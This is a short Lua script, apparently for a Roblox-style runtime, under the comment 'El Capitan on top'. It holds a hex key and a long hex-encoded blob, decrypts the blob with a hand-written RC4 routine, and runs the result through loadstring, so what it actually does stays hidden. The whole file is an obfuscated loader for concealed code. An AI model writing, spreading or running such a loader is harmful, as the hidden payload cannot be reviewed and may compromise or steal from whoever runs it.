--[[ ⚓ El Capitan on top ]]
local k="febc560ab728475e32b26a10303dbe4335da9f98229a9a2eadfcf7cb7e51f077"
local d="eb9f3a29859b9f2457280af6a4df9dea7d7944d7dcc2b63c8c926bfc79746a9520cc6f8e2d40de996d16805a4d9c42f813d70c5eb9fb272ef2788e029322cd49c96686ef368512a6444d9d6a42df948e99ec605e861f7e4010b3ba96c7ccda43ad81e1fb3a5411e75b4b5965f301588c5a387ed389003dd19f00855415a8df722341db3dfa099a0e54879970732a1e217030815937ee5d2adb08ab86805e5728b213fcbbb1278ece14036fc994b583028ad4bb3c79ee310a27c6502a700201fe62ec59fa167d5674a2080da9ebce639a4826249703d15a33a57e8710c630100963ac91f836185090ea9058c29609c21f7ac9ca90c81c54c3b866a5fe96a1b51e5ac06b4a1a2feed79fae7004fb0fbdd115f72044d515661adc5abe6dfbeb70a9fbc07ddff16f72c0c016e0"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
